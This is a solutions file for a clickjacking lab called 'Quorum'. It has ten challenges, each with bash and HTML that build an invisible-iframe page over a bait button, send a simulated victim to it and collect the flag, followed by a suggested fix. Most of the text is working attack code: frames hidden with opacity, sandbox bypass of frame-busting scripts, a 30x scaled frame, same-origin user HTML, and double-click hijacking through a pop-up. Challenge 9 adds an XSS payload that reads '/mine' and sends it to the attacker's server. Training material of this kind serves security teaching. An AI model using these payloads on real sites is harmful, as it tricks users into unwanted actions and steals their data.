# Solutions · Clickjacking (Quorum)

Spoilers. Flags are random for every new container, so this file shows the pages that get
each one. `tests/solve.py` does the same.

Quorum: `http://127.0.0.1:8480` · Suggestion box: `http://127.0.0.1:8482` · Exploit server: `http://localhost:8481`

Run this once. It moves to a scratch folder, joins Quorum (the cookies are in `me.txt`, the
name in `$N`) and defines the helpers.

```bash
B=http://127.0.0.1:8480; X=http://127.0.0.1:8482; E=http://localhost:8481
cd "$(mktemp -d)"
N=me$RANDOM
curl -s -o /dev/null -c me.txt "$B/join" -d "username=$N" -d 'password=Tuesday-2026x'
flag() { grep -o 'FLAG{[^}]*}'; }
tok() { curl -s -b me.txt "$B$1" | grep -o 'name="token" value="[0-9a-f]*' | head -1 | cut -d'"' -f4; }
bait() { printf '<button style="left:%spx;top:%spx">%s</button>' "$2" "$3" "$1"; }
page() {
  printf '<!doctype html><style>body{margin:0} iframe{position:absolute;left:0;top:0;width:900px;height:600px;border:0;opacity:0;z-index:2} button{position:absolute;transform:translate(-50%%,-50%%);z-index:1}</style>%s<iframe %s src="%s" scrolling="no"></iframe>' "$3" "$2" "$1" > page.html
}
send() {
  curl -s -o /dev/null "$E/_/save" -d 'path=/go' --data-urlencode "body@${2:-page.html}"
  curl -s -o /dev/null "$E/_/deliver" -d "victim=$1" -d 'path=/go'
  sleep 12
}
```

`page ADDRESS ATTRIBUTES BUTTONS` writes `page.html`: the address in a frame nobody sees, 900
by 600, over my buttons. `bait LABEL X Y` is one of those buttons, with its middle at that
point. `send WHO` stores the page on the exploit server, sends somebody to it and waits for
the visit. `tok PAGE` reads the form token of a page of mine, and `flag` keeps the flag of
whatever is piped into it.

Every page of Quorum that has one button has it in the same place: its middle is 282 pixels
from the top, and 247 plus half its width from the left.

| # | Challenge | What is in the way | What gets past it |
|---|-----------|--------------------|-------------------|
| 1 | The hall key | nothing | an invisible frame over my button |
| 2 | The closed minutes | `X-Frame-Options: ALLOW-FROM` | nothing: browsers ignore that value |
| 3 | On the list | a field to fill | `?add=` fills it |
| 4 | The armband | a script that empties the page | `sandbox="allow-forms allow-same-origin"` |
| 5 | Are you sure? | a second button, somewhere else | two buttons of mine |
| 6 | The locksmith's number | `DENY` and `frame-ancestors 'none'` | `/m/address-book/share` has neither |
| 7 | Wherever she likes | a click nobody can aim | the button, thirty times as large |
| 8 | A seat at the table | `SAMEORIGIN` and a `Lax` cookie | a notice: a page of Quorum that I write |
| 9 | A personal touch | a self-XSS | the frame fills the form, Jory presses |
| 10 | The association's vote | `DENY`, `frame-ancestors 'none'`, `Lax` | a double click through a window that closes |

---

## 1 · The hall key

```bash
page "$B/keys/lend?to=$N" '' "$(bait 'Click me' 317 282)"
send hollis
curl -s -b me.txt "$B/me" | flag
```

The page of the form says nothing about frames, and Quorum's session cookie is
`SameSite=None`, so in a frame of my site it comes out signed in as whoever looks at it.
Hollis presses my button; the press goes to the frame on top of it, on Lend the key.

**Fix:** `Content-Security-Policy: frame-ancestors 'none'` on every page, and a session
cookie that does not travel in frames of other sites.

## 2 · The closed minutes

```bash
curl -s -o /dev/null -D - -b me.txt "$B/minutes/share?with=$N" | grep -i x-frame
page "$B/minutes/share?with=$N" '' "$(bait 'Click me' 314 282)"
send maren
curl -s -b me.txt "$B/minutes" | flag
```

`ALLOW-FROM` was never supported by every browser and none supports it now. A browser that
does not understand the value behaves as if the header were not there.

**Fix:** `frame-ancestors`, which can name origins and is enforced.

## 3 · On the list

```bash
page "$B/bulletin/list?add=$N@quorum.test" '' "$(bait 'Click me' 322 363)"
send odalys
curl -s -b me.txt "$B/mail" | flag
```

The field takes its value from `?add=`. The address of the frame is mine to choose, so the
form arrives filled and one press is left. The button is 81 pixels lower here, under the
field.

**Fix:** besides the header, do not fill a form that changes something from the address.

## 4 · The armband

```bash
page "$B/committee/roles?member=$N" 'sandbox="allow-forms allow-same-origin"' "$(bait 'Click me' 326 282)"
send ingrid
curl -s -b me.txt "$B/me" | flag
```

The page has a script: inside a frame it empties itself and tries to take over the window.
`sandbox` without `allow-scripts` means the script never runs. `allow-forms` lets the form be
sent and `allow-same-origin` keeps the page what it is, cookies included.

**Fix:** a script is not a defence against frames. The header is.

## 5 · Are you sure?

```bash
curl -s -o /dev/null -b me.txt "$B/claims" -d "token=$(tok /claims)" -d 'what=Bunting' -d 'amount=35'
C=$(curl -s -b me.txt "$B/claims" | grep -o '<tr><td>[0-9]*</td><td>Bunting' | grep -o '[0-9]*' | head -1)
page "$B/claims/approve?id=$C" '' "$(bait 'Click me first' 302 282)$(bait 'Click me next' 638 362)"
send bartek
curl -s -b me.txt "$B/claims" | flag
```

After Approve the site asks again, and Cancel sits exactly where Approve was: a second press
in the same place calls it off. So there are two buttons of mine, the second over
Yes, pay it. The confirmation loads in the same frame between the two presses.

**Fix:** a confirmation is one more button. Ask for something a frame cannot give: the
password, or a typed word.

## 6 · The locksmith's number

```bash
curl -s -o /dev/null -D - -b me.txt "$B/address-book/share?with=$N" | grep -ic 'x-frame\|frame-ancestors'
curl -s -o /dev/null -D - -b me.txt "$B/m/address-book/share?with=$N" | grep -ic 'x-frame\|frame-ancestors'
page "$B/m/address-book/share?with=$N" '' "$(bait 'Click me' 104 282)"
send corin
curl -s -b me.txt "$B/address-book" | flag
```

Two headers on `/address-book/share`, none on `/m/address-book/share`: the mobile version is
the same form by another route, and the headers were added route by route. The mobile page
has no menu on the left, so its button is further left.

**Fix:** set the header in one place, for every response.

## 7 · Wherever she likes

```bash
curl -s -o /dev/null -b me.txt "$B/bookings" -d "token=$(tok /bookings)" -d 'day=Saturday 14 February'
K=$(curl -s -b me.txt "$B/bookings" | grep -o '<tr><td>[0-9]*</td><td>Saturday' | grep -o '[0-9]*' | head -1)
cat > big.html <<END
<!doctype html>
<style>
  html, body { margin: 0; height: 100%; overflow: hidden }
  iframe { position: fixed; left: 0; top: 0; width: 900px; height: 600px; border: 0; opacity: 0; transform-origin: 0 0;
           transform: translate(calc(50vw - 9060px), calc(50vh - 8460px)) scale(30) }
</style>
<h1>Tap anywhere to see the photos of the fair</h1>
<iframe src="$B/bookings/approve?id=$K" scrolling="no"></iframe>
END
send wren big.html
curl -s -b me.txt "$B/bookings" | flag
```

Wren clicks one point of the window and nobody knows which. `scale(30)` makes the Approve
button 3300 by 1380 pixels, and the `translate` puts its middle (302, 282 in the page, so
9060, 8460 after scaling) in the middle of the window: wherever she clicks, she clicks it.

**Fix:** the same header. Where a press lands is the attacker's choice, not the page's.

## 8 · A seat at the table

```bash
cat > notice.html <<END
<style>
  .f { position: fixed; left: 0; top: 0; width: 900px; height: 600px; border: 0; opacity: 0; z-index: 20 }
  .b { position: fixed; left: 292px; top: 282px; transform: translate(-50%, -50%); z-index: 10 }
</style>
<p>Lost: one tabby cat, answers to Biscuit.</p>
<button class="b">Click me</button>
<iframe class="f" src="/office/observers?add=$N" scrolling="no"></iframe>
END
I=$(curl -s -o /dev/null -w '%{redirect_url}' -b me.txt "$B/notices/new" -d "token=$(tok /notices/new)" -d 'title=Lost cat' --data-urlencode 'html@notice.html')
printf '<!doctype html><script>location = "%s"</script>' "$I" > hop.html
send tamsin hop.html
curl -s -b me.txt "$B/me" | flag
```

The office answers `X-Frame-Options: SAMEORIGIN` and its cookie is `Lax`: a frame on my site
is refused, and would be signed out anyway. Both ask whether the page around the frame is
Quorum's. A notice is: it is my HTML on Quorum's origin. Scripts are off there, and none are
needed. The page on the exploit server only takes Tamsin to the notice, where she presses.

**Fix:** user HTML belongs on another origin. Failing that, `frame-src 'none'` on the page
that shows it.

## 9 · A personal touch

```bash
P=$(python3 -c 'import sys, urllib.parse; print(urllib.parse.quote(sys.argv[1], safe=""))' "<img src=x onerror=\"fetch('/mine').then(r=>r.text()).then(t=>navigator.sendBeacon('$E/slips',t))\">")
curl -s -o /dev/null "$E/_/clear" -d ''
page "$X/?name=$P&message=hi" '' "$(bait 'Click me' 97 465)"
send jory
curl -s "$E/_/state.json" | flag
```

The box writes its thank-you with `innerHTML` and the name as it came. Alone that is a
self-XSS: it needs the victim to press Post it with my name in the form. The address fills
the form and the frame gets the press. The handler runs as the box, in Jory's session, reads
`/mine` and sends it to my server. No `sandbox` here: the script has to run.

**Fix:** `textContent`, and the frame header.

## 10 · The association's vote

```bash
cat > two.html <<'END'
<!doctype html>
<style>body { margin: 0 } button { width: 100%; height: 100vh; font-size: 20px }</style>
<button onmousedown="window.close()">Click twice, quickly, to confirm</button>
END
cat > one.html <<END
<!doctype html>
<h1>Your ballot paper is ready</h1>
<button onclick="go()">Click to open it</button>
<script>
function go() {
  var left = screenX + 300 - 150;
  var top = screenY + (outerHeight - innerHeight) + 282 - 100 - 60;
  open('/two', 'w', 'width=300,height=200,left=' + left + ',top=' + top);
  location = '$B/office/delegate?to=$N';
}
</script>
END
curl -s -o /dev/null "$E/_/save" -d 'path=/two' --data-urlencode 'body@two.html'
send ilya one.html
curl -s -b me.txt "$B/me" | flag
```

`DENY`, `frame-ancestors 'none'` and a `Lax` cookie: no frame will ever show this page. It
can still be opened in a window, and a visit from a link carries a `Lax` cookie. When Ilya
presses the first button, my page opens a small window and sends itself to the real page. The
small window is placed so that the middle of its one button is over the middle of Confirm:
300, 282 inside the page, plus where the page is on the screen (`screenX`, `screenY` and the
bars of the browser), minus half the pop-up and its own 60 pixels of bar. Ilya double-clicks.
The first press closes the pop-up, on `mousedown`. The second lands on what was under it.

**Fix:** none of the headers helps. Keep a dangerous button disabled for a moment after the
page appears, or until the pointer has moved over it, and ask for more than a press.
